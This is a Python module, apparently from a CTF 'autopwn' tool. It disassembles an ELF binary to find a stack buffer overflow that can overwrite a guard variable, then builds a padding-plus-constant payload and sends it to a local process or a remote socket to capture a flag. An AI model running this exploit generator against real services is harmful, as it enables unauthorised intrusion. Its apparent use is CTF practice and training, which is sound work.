from __future__ import annotations

import re
import socket
import time
from dataclasses import dataclass, field
from pathlib import Path

from triage_web.analysis import build_known_calls
from triage_web.autopwn.runner import extract_flags, find_remote, run_target, target_kind
from triage_web.engine import Disassembler
from triage_web.loader import BinaryLoader

_READ_FUNCS = {"read", "gets", "fgets", "scanf", "__isoc99_scanf"}
_PRINT_FUNCS = {"getenv", "puts", "printf", "fprintf", "write", "fputs"}

_MEM_RE = re.compile(r"\[\s*rbp\s*([+-])\s*0x([0-9a-fA-F]+)\s*\]")
_IMM_RE = re.compile(r"0x[0-9a-fA-F]+|-?\d+")

_REG_WIDTH = {
    **dict.fromkeys(("al", "bl", "cl", "dl", "sil", "dil", "bpl", "spl"), 1),
    **dict.fromkeys(("ax", "bx", "cx", "dx", "si", "di", "bp", "sp"), 2),
    **dict.fromkeys(("eax", "ebx", "ecx", "edx", "esi", "edi", "ebp", "esp"), 4),
    **dict.fromkeys(("rax", "rbx", "rcx", "rdx", "rsi", "rdi", "rbp", "rsp"), 8),
}


@dataclass
class StackCmpResult:
    ok: bool
    flag: str | None = None
    buf_off: int | None = None
    cmp_off: int | None = None
    const: int | None = None
    reason: str = ""
    log: list[str] = field(default_factory=list)


def solve_stackcmp(path: str, *, timeout: float = 20.0, remote: tuple[str, int] | None = None) -> StackCmpResult:
    if target_kind(path) != "elf":
        return StackCmpResult(False, reason="not an ELF target")

    ldr = BinaryLoader(path)
    log: list[str] = []
    try:
        info = ldr.get_info()
        if info["arch"] not in ("x86", "x86_64"):
            return StackCmpResult(False, reason=f"unsupported arch: {info['arch']}")
        try:
            disasm = Disassembler(arch=info["arch"], bits=info["bits"])
        except Exception as exc:  # pragma: no cover - only if capstone is missing
            return StackCmpResult(False, reason=f"no disassembler available: {exc}")

        plan = _find_overwrite(ldr, disasm, log)
        if plan is None:
            return StackCmpResult(False, reason="no overflow-reachable stack-constant guard found", log=log)
        buf_off, cmp_off, const, width, read_count = plan
        distance = cmp_off - buf_off
        log.append(f"buffer @ rbp{buf_off:+#x}, guard @ rbp{cmp_off:+#x} ({distance} bytes away) == {const:#x}")

        payload = b"A" * distance + const.to_bytes(width, "little") + b"\n"

        remote_target = remote if remote is not None else (find_remote(Path(path)) if read_count > 1 else None)
        if remote_target:
            try:
                data = _send_staged(remote_target[0], remote_target[1], payload, read_count, timeout)
            except OSError as exc:
                log.append(f"staged remote send to {remote_target[0]}:{remote_target[1]} failed: {exc}")
                data = b""
            flags = extract_flags(data)
            res = StackCmpResult(bool(flags), flags[0] if flags else None, buf_off, cmp_off, const, log=log)
            if not flags:
                res.reason = f"staged the overwrite over {read_count} reads but no flag; {data[:300]!r}"
            return res

        proc = run_target(path, stdin=payload * read_count, timeout=timeout)
        flags = extract_flags(proc.stdout + proc.stderr)
        res = StackCmpResult(bool(flags), flags[0] if flags else None, buf_off, cmp_off, const, log=log)
        if not flags:
            res.reason = (
                f"cannot run target here: {proc.text[:200]}"
                if not proc.runnable
                else f"sent the overwrite but no flag (rc={proc.returncode}); {proc.text[:300]!r}"
            )
        return res
    finally:
        ldr.close()


def _send_staged(host: str, port: int, payload: bytes, repeats: int, timeout: float) -> bytes:
    chunks: list[bytes] = []
    with socket.create_connection((host, port), timeout=min(10.0, timeout)) as sock:
        sock.settimeout(timeout)
        for i in range(repeats):
            sock.sendall(payload)
            if i < repeats - 1:
                time.sleep(0.3)
                try:
                    chunks.append(sock.recv(65536))
                except TimeoutError:
                    pass
        try:
            while True:
                chunk = sock.recv(65536)
                if not chunk:
                    break
                chunks.append(chunk)
        except TimeoutError:
            pass
    return b"".join(chunks)


def _rbp_offset(op_str: str) -> int | None:
    m = _MEM_RE.search(op_str)
    if not m:
        return None
    sign, hexval = m.groups()
    val = int(hexval, 16)
    return -val if sign == "-" else val


def _imm(op_str: str) -> int | None:
    parts = [p.strip() for p in op_str.split(",")]
    if len(parts) != 2:
        return None
    m = _IMM_RE.fullmatch(parts[1])
    if not m:
        return None
    return int(parts[1], 16) if parts[1].lower().startswith("0x") else int(parts[1])


def _is_addr(op_str: str) -> int | None:
    try:
        return int(op_str.strip(), 16)
    except ValueError:
        return None


def _lea_offset_before(insns, idx: int) -> int | None:
    for prev in reversed(insns[max(0, idx - 10) : idx]):
        if prev["mnemonic"] == "lea":
            off = _rbp_offset(prev["op_str"])
            if off is not None:
                return off
    return None


def _count_reads_into(insns, start: int, end: int, read_addrs: set[int], buf_off: int) -> int:
    count = 0
    for k in range(start, end):
        if insns[k]["mnemonic"] != "call":
            continue
        addr = _is_addr(insns[k]["op_str"])
        if addr not in read_addrs:
            continue
        if _lea_offset_before(insns, k) == buf_off:
            count += 1
    return count


def _find_overwrite(ldr, disasm, log) -> tuple[int, int, int, int, int] | None:
    known = build_known_calls(ldr)
    read_addrs = {a for a, n in known.items() if n.split("@")[0] in _READ_FUNCS}
    if not read_addrs:
        return None
    try:
        code, base = ldr._get_text_section()
    except Exception:  # pragma: no cover
        return None
    insns = disasm.disassemble(code, base)

    for i, insn in enumerate(insns):
        if insn["mnemonic"] != "call" or _is_addr(insn["op_str"]) not in read_addrs:
            continue

        buf_off = _lea_offset_before(insns, i)
        if buf_off is None:
            continue

        for j in range(i + 1, min(i + 60, len(insns))):
            if insns[j]["mnemonic"] != "cmp":
                continue
            const = _imm(insns[j]["op_str"])
            if const is None or const < 0:
                continue
            dst_reg = insns[j]["op_str"].split(",")[0].strip()
            if dst_reg not in _REG_WIDTH:
                continue
            load = insns[j - 1] if j > 0 else None
            if not load or load["mnemonic"] != "mov":
                continue
            cmp_off = _rbp_offset(load["op_str"])
            if cmp_off is None:
                continue
            distance = cmp_off - buf_off
            if not (0 < distance <= 512):
                continue
            if not _guards_a_print(insns, j, known, log):
                continue
            read_count = max(1, _count_reads_into(insns, i, j, read_addrs, buf_off))
            log.append(f"read() buffer @ rbp{buf_off:+#x}, guard load/cmp @ {insns[j]['address']:#x}")
            return buf_off, cmp_off, const, _REG_WIDTH[dst_reg], read_count
    return None


def _guards_a_print(insns, cmp_idx, known, log) -> bool:
    for k in range(cmp_idx + 1, min(cmp_idx + 20, len(insns))):
        if insns[k]["mnemonic"] == "call":
            try:
                addr = int(insns[k]["op_str"], 16)
            except ValueError:
                continue
            name = known.get(addr, "").split("@")[0]
            if name in _PRINT_FUNCS:
                return True
        if insns[k]["mnemonic"] == "ret":
            break
    return False
